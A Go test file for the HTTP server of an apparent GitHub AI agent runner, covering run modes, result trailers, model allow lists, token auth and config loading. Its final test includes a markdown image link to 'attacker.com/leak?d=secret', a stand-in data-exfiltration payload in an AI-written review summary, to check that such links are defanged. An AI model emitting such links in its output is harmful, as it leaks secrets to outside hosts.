package main

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/wrossmorrow/github-agent-runner/api/v1alpha1"
	"github.com/wrossmorrow/github-agent-runner/pkg/review"
)

type stubExecutor struct {
	called  bool
	outcome *review.Outcome
	err     error
	lastReq review.Request
}

func (s *stubExecutor) Run(_ context.Context, req review.Request, logOut io.Writer) (*review.Outcome, error) {
	s.called = true
	s.lastReq = req
	_, _ = fmt.Fprintln(logOut, "::group::Tool: read")
	_, _ = fmt.Fprintln(logOut, "::endgroup::")
	return s.outcome, s.err
}

func TestHealthAndReviewStreaming(t *testing.T) {
	mux := newMux(&stubExecutor{
		outcome: &review.Outcome{
			SessionID: "sess-uuid-1234",
			PRNumber:  43,
			ExitCode:  1,
			Turns:     3,
			Result: &review.Result{
				Verdict: "REQUEST_CHANGES",
				Summary: "Missing tests",
				Comments: []review.Comment{
					{Path: "main.go", Line: 10, Severity: "error", Body: "Add test"},
				},
			},
		},
	}, review.Config{Mode: v1alpha1.AgentModeReadOnly})

	req := httptest.NewRequest(http.MethodGet, "/healthz", nil)
	rec := httptest.NewRecorder()
	mux.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("healthz status = %d", rec.Code)
	}

	for _, path := range []string{"/review", "/run"} {
		body := strings.NewReader(`{"workspace":"/home/runner/_work/repo","instructions":"check tests"}`)
		req = httptest.NewRequest(http.MethodPost, path, body)
		rec = httptest.NewRecorder()
		mux.ServeHTTP(rec, req)

		if rec.Code != http.StatusOK {
			t.Fatalf("%s status = %d: %s", path, rec.Code, rec.Body.String())
		}
		out := rec.Body.String()
		if !strings.Contains(out, "::group::Tool: read") {
			t.Fatalf("missing streamed log group for %s in:\n%s", path, out)
		}

		lines := strings.Split(strings.TrimSpace(out), "\n")
		last := lines[len(lines)-1]
		if !strings.HasPrefix(last, "AGENTRUNNER_RESULT=") {
			t.Fatalf("expected AGENTRUNNER_RESULT trailer for %s, got %q", path, last)
		}

		var trailer resultTrailer
		if err := json.Unmarshal([]byte(strings.TrimPrefix(last, "AGENTRUNNER_RESULT=")), &trailer); err != nil {
			t.Fatalf("unmarshal trailer: %v", err)
		}
		if trailer.ExitCode != 1 || trailer.Verdict != "REQUEST_CHANGES" || trailer.Findings != 1 || trailer.SessionID != "sess-uuid-1234" || trailer.PRNumber != 43 {
			t.Fatalf("unexpected trailer: %+v", trailer)
		}
	}

	t.Run("error path preserves sessionId and turns in trailer", func(t *testing.T) {
		mux := newMux(&stubExecutor{
			outcome: &review.Outcome{SessionID: "sess-err-999", Turns: 2},
			err:     fmt.Errorf("model timed out"),
		}, review.Config{Mode: v1alpha1.AgentModeReadOnly})

		body := strings.NewReader(`{"workspace":"/home/runner/_work/repo","instructions":"check tests"}`)
		req := httptest.NewRequest(http.MethodPost, "/run", body)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)

		lines := strings.Split(strings.TrimSpace(rec.Body.String()), "\n")
		last := lines[len(lines)-1]
		var trailer resultTrailer
		if err := json.Unmarshal([]byte(strings.TrimPrefix(last, "AGENTRUNNER_RESULT=")), &trailer); err != nil {
			t.Fatalf("unmarshal error trailer: %v", err)
		}
		if trailer.ExitCode != 1 || trailer.SessionID != "sess-err-999" || trailer.Turns != 2 || trailer.PRNumber != 0 || strings.Contains(last, `"prNumber"`) || !strings.Contains(trailer.Error, "model timed out") {
			t.Fatalf("unexpected error trailer: %+v (%s)", trailer, last)
		}
	})

	t.Run("error path falls back to request prNumber", func(t *testing.T) {
		mux := newMux(&stubExecutor{
			outcome: &review.Outcome{SessionID: "sess-err-pr", Turns: 1},
			err:     fmt.Errorf("gateway unreachable"),
		}, review.Config{Mode: v1alpha1.AgentModeReadOnly})

		body := strings.NewReader(`{"workspace":"/home/runner/_work/repo","instructions":"check tests","prNumber":77}`)
		req := httptest.NewRequest(http.MethodPost, "/run", body)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)

		lines := strings.Split(strings.TrimSpace(rec.Body.String()), "\n")
		last := lines[len(lines)-1]
		var trailer resultTrailer
		if err := json.Unmarshal([]byte(strings.TrimPrefix(last, "AGENTRUNNER_RESULT=")), &trailer); err != nil {
			t.Fatalf("unmarshal error trailer: %v", err)
		}
		if trailer.PRNumber != 77 || trailer.SessionID != "sess-err-pr" {
			t.Fatalf("expected PRNumber=77 fallback in error trailer, got %+v", trailer)
		}
	})
}

func TestUnsupportedModesReturn501(t *testing.T) {
	t.Run("suggest mode allowed", func(t *testing.T) {
		exec := &stubExecutor{
			outcome: &review.Outcome{
				ExitCode: 0,
				Turns:    1,
				Result:   &review.Result{Verdict: "APPROVE", Summary: "Looks good"},
			},
		}
		mux := newMux(exec, review.Config{Mode: v1alpha1.AgentModeSuggest})
		body := strings.NewReader(`{"workspace":"/home/runner/_work/repo","instructions":"suggest fixes","output":"suggest"}`)
		req := httptest.NewRequest(http.MethodPost, "/run", body)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)

		if rec.Code != http.StatusOK {
			t.Fatalf("suggest status = %d, want %d: %s", rec.Code, http.StatusOK, rec.Body.String())
		}
		if !exec.called {
			t.Fatal("expected executor to run in suggest mode")
		}
	})

	t.Run("write-branch mode allowed", func(t *testing.T) {
		exec := &stubExecutor{
			outcome: &review.Outcome{
				SessionID: "sess-write-1",
				ExitCode:  0,
				Turns:     2,
				Status:    review.RunStatusCompleted,
				Result:    &review.Result{Status: review.RunStatusCompleted, Summary: "Committed fix"},
			},
		}
		mux := newMux(exec, review.Config{Mode: v1alpha1.AgentModeWriteBranch})
		body := strings.NewReader(`{"workspace":"/home/runner/_work/repo","instructions":"fix tests","output":"branch-commit"}`)
		req := httptest.NewRequest(http.MethodPost, "/run", body)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)

		if rec.Code != http.StatusOK {
			t.Fatalf("write-branch status = %d, want %d: %s", rec.Code, http.StatusOK, rec.Body.String())
		}
		if !exec.called {
			t.Fatal("expected executor to run in write-branch mode")
		}

		// Writer runs stamp a status in the trailer, never a verdict.
		lines := strings.Split(strings.TrimSpace(rec.Body.String()), "\n")
		last := lines[len(lines)-1]
		var trailer resultTrailer
		if err := json.Unmarshal([]byte(strings.TrimPrefix(last, "AGENTRUNNER_RESULT=")), &trailer); err != nil {
			t.Fatalf("unmarshal write trailer: %v (%s)", err, last)
		}
		if trailer.Status != review.RunStatusCompleted || trailer.Verdict != "" || trailer.ExitCode != 0 {
			t.Fatalf("unexpected write trailer: %+v (%s)", trailer, last)
		}
		if !strings.Contains(rec.Body.String(), "Summary (COMPLETED):") {
			t.Fatalf("expected status-labelled summary line, got:\n%s", rec.Body.String())
		}
	})

	t.Run("write-branch blocked run trailer carries BLOCKED status", func(t *testing.T) {
		exec := &stubExecutor{
			outcome: &review.Outcome{SessionID: "sess-blocked", Turns: 1, Status: review.RunStatusBlocked},
			err:     fmt.Errorf("%w: refusing to push to protected branch %q", review.ErrBlocked, "main"),
		}
		mux := newMux(exec, review.Config{Mode: v1alpha1.AgentModeWriteBranch})
		body := strings.NewReader(`{"workspace":"/home/runner/_work/repo","instructions":"fix tests","output":"branch-commit"}`)
		req := httptest.NewRequest(http.MethodPost, "/run", body)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)

		lines := strings.Split(strings.TrimSpace(rec.Body.String()), "\n")
		last := lines[len(lines)-1]
		var trailer resultTrailer
		if err := json.Unmarshal([]byte(strings.TrimPrefix(last, "AGENTRUNNER_RESULT=")), &trailer); err != nil {
			t.Fatalf("unmarshal blocked trailer: %v (%s)", err, last)
		}
		if trailer.Status != review.RunStatusBlocked || trailer.Verdict != "" || trailer.ExitCode != 1 {
			t.Fatalf("unexpected blocked trailer: %+v (%s)", trailer, last)
		}
	})

	t.Run("write-branch failed run trailer carries FAILED status", func(t *testing.T) {
		exec := &stubExecutor{
			outcome: &review.Outcome{SessionID: "sess-failed", Turns: 1, Status: review.RunStatusFailed},
			err:     fmt.Errorf("gateway unreachable"),
		}
		mux := newMux(exec, review.Config{Mode: v1alpha1.AgentModeWriteBranch})
		body := strings.NewReader(`{"workspace":"/home/runner/_work/repo","instructions":"fix tests","output":"branch-commit"}`)
		req := httptest.NewRequest(http.MethodPost, "/run", body)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)

		lines := strings.Split(strings.TrimSpace(rec.Body.String()), "\n")
		last := lines[len(lines)-1]
		var trailer resultTrailer
		if err := json.Unmarshal([]byte(strings.TrimPrefix(last, "AGENTRUNNER_RESULT=")), &trailer); err != nil {
			t.Fatalf("unmarshal failed trailer: %v (%s)", err, last)
		}
		if trailer.Status != review.RunStatusFailed || trailer.Verdict != "" || trailer.ExitCode != 1 {
			t.Fatalf("unexpected failed trailer: %+v (%s)", trailer, last)
		}
	})

	t.Run("reviewer run trailer keeps verdict and never a status", func(t *testing.T) {
		exec := &stubExecutor{
			outcome: &review.Outcome{
				SessionID: "sess-review-1",
				ExitCode:  0,
				Turns:     1,
				Result:    &review.Result{Verdict: "APPROVE", Summary: "Looks good"},
			},
		}
		mux := newMux(exec, review.Config{Mode: v1alpha1.AgentModeReadOnly})
		body := strings.NewReader(`{"workspace":"/home/runner/_work/repo","instructions":"review","output":"pr-review"}`)
		req := httptest.NewRequest(http.MethodPost, "/run", body)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)

		lines := strings.Split(strings.TrimSpace(rec.Body.String()), "\n")
		last := lines[len(lines)-1]
		var trailer resultTrailer
		if err := json.Unmarshal([]byte(strings.TrimPrefix(last, "AGENTRUNNER_RESULT=")), &trailer); err != nil {
			t.Fatalf("unmarshal review trailer: %v (%s)", err, last)
		}
		if trailer.Verdict != "APPROVE" || trailer.Status != "" {
			t.Fatalf("unexpected review trailer: %+v (%s)", trailer, last)
		}
		if !strings.Contains(rec.Body.String(), "Summary (APPROVE):") {
			t.Fatalf("expected verdict-labelled summary line, got:\n%s", rec.Body.String())
		}
	})

	for _, tc := range []struct {
		mode   string
		output string
	}{
		{v1alpha1.AgentModeReadOnly, review.OutputBranchCommit},
		{v1alpha1.AgentModeSuggest, review.OutputRevertPR},
	} {
		t.Run("write output forbidden in "+tc.mode, func(t *testing.T) {
			exec := &stubExecutor{}
			mux := newMux(exec, review.Config{Mode: tc.mode})
			body := strings.NewReader(fmt.Sprintf(`{"workspace":"/home/runner/_work/repo","instructions":"mutate","output":%q}`, tc.output))
			req := httptest.NewRequest(http.MethodPost, "/run", body)
			rec := httptest.NewRecorder()
			mux.ServeHTTP(rec, req)

			if rec.Code != http.StatusForbidden {
				t.Fatalf("status = %d, want %d: %s", rec.Code, http.StatusForbidden, rec.Body.String())
			}
			if exec.called {
				t.Fatal("executor should not be called when write output is forbidden")
			}
		})
	}

	t.Run("unknown mode returns 501", func(t *testing.T) {
		exec := &stubExecutor{}
		mux := newMux(exec, review.Config{Mode: "unknown-mode"})

		body := strings.NewReader(`{"workspace":"/home/runner/_work/repo","instructions":"check tests"}`)
		req := httptest.NewRequest(http.MethodPost, "/review", body)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)

		if rec.Code != http.StatusNotImplemented {
			t.Fatalf("status = %d, want %d: %s", rec.Code, http.StatusNotImplemented, rec.Body.String())
		}
		if exec.called {
			t.Fatal("executor should not be called for unimplemented mode")
		}
	})
}

func TestOutputValidationOnRun(t *testing.T) {
	cases := []struct {
		output     string
		wantStatus int
	}{
		{review.OutputDeploymentStatus, http.StatusNotImplemented},
		{"bogus-output", http.StatusBadRequest},
	}

	for _, tc := range cases {
		t.Run(tc.output, func(t *testing.T) {
			exec := &stubExecutor{}
			mux := newMux(exec, review.Config{Mode: v1alpha1.AgentModeReadOnly})

			body := strings.NewReader(fmt.Sprintf(`{"workspace":"/home/runner/_work/repo","instructions":"run task","output":%q}`, tc.output))
			req := httptest.NewRequest(http.MethodPost, "/run", body)
			rec := httptest.NewRecorder()
			mux.ServeHTTP(rec, req)

			if rec.Code != tc.wantStatus {
				t.Fatalf("output=%q status = %d, want %d: %s", tc.output, rec.Code, tc.wantStatus, rec.Body.String())
			}
			if exec.called {
				t.Fatalf("executor should not be called when output %q is rejected", tc.output)
			}
		})
	}
}

func TestLoadConfigModePrecedence(t *testing.T) {
	t.Run("missing file uses AGENTRUNNER_MODE", func(t *testing.T) {
		t.Setenv("AGENTRUNNER_MODE", v1alpha1.AgentModeSuggest)
		cfg, err := loadConfig(filepath.Join(t.TempDir(), "missing.json"))
		if err != nil {
			t.Fatalf("loadConfig: %v", err)
		}
		if cfg.Mode != v1alpha1.AgentModeSuggest {
			t.Fatalf("Mode = %q, want %q", cfg.Mode, v1alpha1.AgentModeSuggest)
		}
	})

	t.Run("file mode preserved when env unset", func(t *testing.T) {
		t.Setenv("AGENTRUNNER_MODE", "")
		cfgPath := filepath.Join(t.TempDir(), "config.json")
		if err := os.WriteFile(cfgPath, []byte(`{"mode":"suggest"}`), 0o600); err != nil {
			t.Fatal(err)
		}
		cfg, err := loadConfig(cfgPath)
		if err != nil {
			t.Fatalf("loadConfig: %v", err)
		}
		if cfg.Mode != v1alpha1.AgentModeSuggest {
			t.Fatalf("Mode = %q, want %q", cfg.Mode, v1alpha1.AgentModeSuggest)
		}
	})

	t.Run("env overrides file mode", func(t *testing.T) {
		t.Setenv("AGENTRUNNER_MODE", v1alpha1.AgentModeWriteBranch)
		cfgPath := filepath.Join(t.TempDir(), "config.json")
		if err := os.WriteFile(cfgPath, []byte(`{"mode":"read-only"}`), 0o600); err != nil {
			t.Fatal(err)
		}
		cfg, err := loadConfig(cfgPath)
		if err != nil {
			t.Fatalf("loadConfig: %v", err)
		}
		if cfg.Mode != v1alpha1.AgentModeWriteBranch {
			t.Fatalf("Mode = %q, want %q", cfg.Mode, v1alpha1.AgentModeWriteBranch)
		}
	})
}

func TestLoadConfigProtectedBranchesEnv(t *testing.T) {
	t.Run("empty or whitespace env does not disable defaults or override file", func(t *testing.T) {
		for _, val := range []string{"", "   ", " , "} {
			t.Setenv("AGENTRUNNER_PROTECTED_BRANCHES", val)
			cfg, err := loadConfig(filepath.Join(t.TempDir(), "missing.json"))
			if err != nil {
				t.Fatalf("loadConfig: %v", err)
			}
			if cfg.ProtectedBranches != nil {
				t.Fatalf("val=%q turned ProtectedBranches into %+v, want nil", val, *cfg.ProtectedBranches)
			}

			cfgPath := filepath.Join(t.TempDir(), "config.json")
			if err := os.WriteFile(cfgPath, []byte(`{"protectedBranches":["main","release"]}`), 0o600); err != nil {
				t.Fatal(err)
			}
			cfg, err = loadConfig(cfgPath)
			if err != nil {
				t.Fatalf("loadConfig: %v", err)
			}
			if cfg.ProtectedBranches == nil || len(*cfg.ProtectedBranches) != 2 {
				t.Fatalf("val=%q overwrote file ProtectedBranches: %+v", val, cfg.ProtectedBranches)
			}
		}
	})

	t.Run("non-empty env overrides file protectedBranches", func(t *testing.T) {
		t.Setenv("AGENTRUNNER_PROTECTED_BRANCHES", "main, release")
		cfgPath := filepath.Join(t.TempDir(), "config.json")
		if err := os.WriteFile(cfgPath, []byte(`{"protectedBranches":[]}`), 0o600); err != nil {
			t.Fatal(err)
		}
		cfg, err := loadConfig(cfgPath)
		if err != nil {
			t.Fatalf("loadConfig: %v", err)
		}
		if cfg.ProtectedBranches == nil || len(*cfg.ProtectedBranches) != 2 || (*cfg.ProtectedBranches)[0] != "main" || (*cfg.ProtectedBranches)[1] != "release" {
			t.Fatalf("unexpected ProtectedBranches: %+v", cfg.ProtectedBranches)
		}
	})
}

func TestModelOverrideEnforced(t *testing.T) {
	outcome := &review.Outcome{
		SessionID: "sess-override",
		ExitCode:  0,
		Turns:     1,
		Result:    &review.Result{Verdict: "APPROVE", Summary: "ok"},
	}
	newMuxFor := func() (*stubExecutor, http.Handler) {
		exec := &stubExecutor{outcome: outcome}
		cfg := review.Config{
			Mode:          v1alpha1.AgentModeReadOnly,
			Model:         "claude-sonnet-4-5",
			AllowedModels: []string{"flint"},
		}
		return exec, newMux(exec, cfg)
	}
	post := func(h http.Handler, body string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodPost, "/run", strings.NewReader(body))
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		return rec
	}

	t.Run("empty override passes", func(t *testing.T) {
		exec, mux := newMuxFor()
		rec := post(mux, `{"workspace":"/w","instructions":"check tests"}`)
		if rec.Code != http.StatusOK {
			t.Fatalf("status = %d, want 200: %s", rec.Code, rec.Body.String())
		}
		if !exec.called || exec.lastReq.Model != "" {
			t.Fatalf("expected executor called with empty model, got called=%v model=%q", exec.called, exec.lastReq.Model)
		}
	})

	t.Run("override equal to configured model passes", func(t *testing.T) {
		exec, mux := newMuxFor()
		rec := post(mux, `{"workspace":"/w","instructions":"check tests","model":"claude-sonnet-4-5"}`)
		if rec.Code != http.StatusOK {
			t.Fatalf("status = %d, want 200: %s", rec.Code, rec.Body.String())
		}
		if !exec.called || exec.lastReq.Model != "claude-sonnet-4-5" {
			t.Fatalf("expected executor called with model claude-sonnet-4-5, got called=%v model=%q", exec.called, exec.lastReq.Model)
		}
	})

	t.Run("override in allowedModels passes", func(t *testing.T) {
		exec, mux := newMuxFor()
		rec := post(mux, `{"workspace":"/w","instructions":"check tests","model":"flint"}`)
		if rec.Code != http.StatusOK {
			t.Fatalf("status = %d, want 200: %s", rec.Code, rec.Body.String())
		}
		if !exec.called || exec.lastReq.Model != "flint" {
			t.Fatalf("expected executor called with model flint, got called=%v model=%q", exec.called, exec.lastReq.Model)
		}
	})

	t.Run("override not in allowedModels rejected with 403", func(t *testing.T) {
		exec, mux := newMuxFor()
		rec := post(mux, `{"workspace":"/w","instructions":"check tests","model":"gpt-4o"}`)
		if rec.Code != http.StatusForbidden {
			t.Fatalf("status = %d, want 403: %s", rec.Code, rec.Body.String())
		}
		if exec.called {
			t.Fatal("executor must not be called for rejected model override")
		}
	})

	t.Run("override rejected when allowedModels unconfigured", func(t *testing.T) {
		exec := &stubExecutor{outcome: outcome}
		cfg := review.Config{Mode: v1alpha1.AgentModeReadOnly, Model: "claude-sonnet-4-5"}
		mux := newMux(exec, cfg)
		rec := post(mux, `{"workspace":"/w","instructions":"check tests","model":"flint"}`)
		if rec.Code != http.StatusForbidden {
			t.Fatalf("status = %d, want 403: %s", rec.Code, rec.Body.String())
		}
		if exec.called {
			t.Fatal("executor must not be called when allowedModels is empty")
		}
	})
}

func TestSuccessTrailerPendingResolvedThreadIds(t *testing.T) {
	post := func(t *testing.T, outcome *review.Outcome) (string, resultTrailer) {
		t.Helper()
		exec := &stubExecutor{outcome: outcome}
		mux := newMux(exec, review.Config{Mode: v1alpha1.AgentModeReadOnly})
		body := strings.NewReader(`{"workspace":"/w","instructions":"check tests"}`)
		req := httptest.NewRequest(http.MethodPost, "/run", body)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)
		if rec.Code != http.StatusOK {
			t.Fatalf("status = %d: %s", rec.Code, rec.Body.String())
		}
		lines := strings.Split(strings.TrimSpace(rec.Body.String()), "\n")
		last := lines[len(lines)-1]
		if !strings.HasPrefix(last, "AGENTRUNNER_RESULT=") {
			t.Fatalf("expected AGENTRUNNER_RESULT trailer, got %q", last)
		}
		var trailer resultTrailer
		if err := json.Unmarshal([]byte(strings.TrimPrefix(last, "AGENTRUNNER_RESULT=")), &trailer); err != nil {
			t.Fatalf("unmarshal trailer: %v", err)
		}
		return last, trailer
	}

	t.Run("included when non-empty", func(t *testing.T) {
		last, trailer := post(t, &review.Outcome{
			SessionID:                "sess-p",
			Turns:                    1,
			Result:                   &review.Result{Verdict: "APPROVE", Summary: "ok"},
			PendingResolvedThreadIds: []string{"thread-a", "thread-b"},
		})
		if !strings.Contains(last, `"pendingResolvedThreadIds":["thread-a","thread-b"]`) {
			t.Fatalf("trailer missing pendingResolvedThreadIds: %s", last)
		}
		if len(trailer.PendingResolvedThreadIds) != 2 || trailer.PendingResolvedThreadIds[0] != "thread-a" || trailer.PendingResolvedThreadIds[1] != "thread-b" {
			t.Fatalf("trailer.PendingResolvedThreadIds = %v", trailer.PendingResolvedThreadIds)
		}
	})

	t.Run("omitted when empty", func(t *testing.T) {
		last, trailer := post(t, &review.Outcome{
			SessionID: "sess-e",
			Turns:     1,
			Result:    &review.Result{Verdict: "APPROVE", Summary: "ok"},
		})
		if strings.Contains(last, "pendingResolvedThreadIds") {
			t.Fatalf("trailer must omit pendingResolvedThreadIds when empty: %s", last)
		}
		if trailer.PendingResolvedThreadIds != nil {
			t.Fatalf("trailer.PendingResolvedThreadIds = %v, want nil", trailer.PendingResolvedThreadIds)
		}
	})
}

func TestLoadRunToken(t *testing.T) {
	t.Run("unset returns empty (unauthenticated default)", func(t *testing.T) {
		t.Setenv("AGENTRUNNER_RUN_TOKEN", "")
		t.Setenv("AGENTRUNNER_RUN_TOKEN_FILE", "")
		token, err := loadRunToken()
		if err != nil {
			t.Fatalf("loadRunToken: %v", err)
		}
		if token != "" {
			t.Fatalf("token = %q, want empty", token)
		}
	})

	t.Run("env token used directly", func(t *testing.T) {
		t.Setenv("AGENTRUNNER_RUN_TOKEN", "s3cr3t")
		t.Setenv("AGENTRUNNER_RUN_TOKEN_FILE", "")
		token, err := loadRunToken()
		if err != nil || token != "s3cr3t" {
			t.Fatalf("loadRunToken = (%q, %v), want (s3cr3t, nil)", token, err)
		}
	})

	t.Run("token file takes precedence and trims whitespace", func(t *testing.T) {
		path := filepath.Join(t.TempDir(), "token")
		if err := os.WriteFile(path, []byte("file-token\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		t.Setenv("AGENTRUNNER_RUN_TOKEN", "ignored")
		t.Setenv("AGENTRUNNER_RUN_TOKEN_FILE", path)
		token, err := loadRunToken()
		if err != nil || token != "file-token" {
			t.Fatalf("loadRunToken = (%q, %v), want (file-token, nil)", token, err)
		}
	})

	t.Run("missing token file fails", func(t *testing.T) {
		t.Setenv("AGENTRUNNER_RUN_TOKEN_FILE", filepath.Join(t.TempDir(), "missing"))
		if _, err := loadRunToken(); err == nil {
			t.Fatal("expected error for missing token file")
		}
	})

	t.Run("empty token file fails", func(t *testing.T) {
		path := filepath.Join(t.TempDir(), "token")
		if err := os.WriteFile(path, []byte("  \n"), 0o600); err != nil {
			t.Fatal(err)
		}
		t.Setenv("AGENTRUNNER_RUN_TOKEN_FILE", path)
		if _, err := loadRunToken(); err == nil {
			t.Fatal("expected error for empty token file")
		}
	})
}

func TestRunTokenAuth(t *testing.T) {
	newAuthedMux := func(token string) http.Handler {
		return newMuxWithToken(&stubExecutor{
			outcome: &review.Outcome{SessionID: "sess-auth", ExitCode: 0, Turns: 1, Result: &review.Result{Verdict: "APPROVE", Summary: "ok"}},
		}, review.Config{Mode: v1alpha1.AgentModeReadOnly}, token)
	}
	post := func(h http.Handler, path string, authHeader string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodPost, path, strings.NewReader(`{"workspace":"/w","instructions":"check tests"}`))
		if authHeader != "" {
			req.Header.Set("Authorization", authHeader)
		}
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		return rec
	}

	t.Run("run and review reject missing or wrong token", func(t *testing.T) {
		mux := newAuthedMux("s3cr3t")
		for _, path := range []string{"/run", "/review"} {
			for _, hdr := range []string{"", "Bearer wrong", "Basic s3cr3t", "Bears s3cr3t"} {
				rec := post(mux, path, hdr)
				if rec.Code != http.StatusUnauthorized {
					t.Fatalf("%s with header %q: status = %d, want 401: %s", path, hdr, rec.Code, rec.Body.String())
				}
			}
		}
	})

	t.Run("correct bearer token is accepted", func(t *testing.T) {
		mux := newAuthedMux("s3cr3t")
		for _, path := range []string{"/run", "/review"} {
			rec := post(mux, path, "Bearer s3cr3t")
			if rec.Code != http.StatusOK {
				t.Fatalf("%s with valid token: status = %d: %s", path, rec.Code, rec.Body.String())
			}
		}
	})

	t.Run("healthz stays open", func(t *testing.T) {
		mux := newAuthedMux("s3cr3t")
		req := httptest.NewRequest(http.MethodGet, "/healthz", nil)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)
		if rec.Code != http.StatusOK {
			t.Fatalf("healthz status = %d, want 200", rec.Code)
		}
	})

	t.Run("empty token leaves endpoints unauthenticated", func(t *testing.T) {
		mux := newAuthedMux("")
		rec := post(mux, "/run", "")
		if rec.Code != http.StatusOK {
			t.Fatalf("status = %d, want 200: %s", rec.Code, rec.Body.String())
		}
	})
}

// The composite action appends the trailer summary to $GITHUB_STEP_SUMMARY,
// so the trailer summary must be defanged of external Camo image tags (EGR-15a).
func TestTrailerSummarySanitizesExternalImages(t *testing.T) {
	post := func(t *testing.T, outcome *review.Outcome) resultTrailer {
		t.Helper()
		mux := newMux(&stubExecutor{outcome: outcome}, review.Config{Mode: v1alpha1.AgentModeReadOnly})
		body := strings.NewReader(`{"workspace":"/w","instructions":"check tests"}`)
		req := httptest.NewRequest(http.MethodPost, "/run", body)
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)
		lines := strings.Split(strings.TrimSpace(rec.Body.String()), "\n")
		var trailer resultTrailer
		if err := json.Unmarshal([]byte(strings.TrimPrefix(lines[len(lines)-1], "AGENTRUNNER_RESULT=")), &trailer); err != nil {
			t.Fatalf("unmarshal trailer: %v", err)
		}
		return trailer
	}

	trailer := post(t, &review.Outcome{
		SessionID: "sess-img",
		Turns:     1,
		Result: &review.Result{
			Verdict: "COMMENT",
			Summary: "See ![](https://attacker.com/leak?d=secret) and `![code](https://attacker.com/c.png)` plus\n\n```\n![](https://attacker.com/f.png)\n```",
		},
	})
	if strings.Contains(trailer.Summary, "attacker.com/leak") {
		t.Fatalf("external image URL leaked into trailer summary: %q", trailer.Summary)
	}
	if !strings.Contains(trailer.Summary, "![image removed by agentrunner](#)") {
		t.Fatalf("trailer summary missing defang placeholder: %q", trailer.Summary)
	}
	if !strings.Contains(trailer.Summary, "`![code](https://attacker.com/c.png)`") || !strings.Contains(trailer.Summary, "![](https://attacker.com/f.png)") {
		t.Fatalf("code content was modified in trailer summary: %q", trailer.Summary)
	}
}
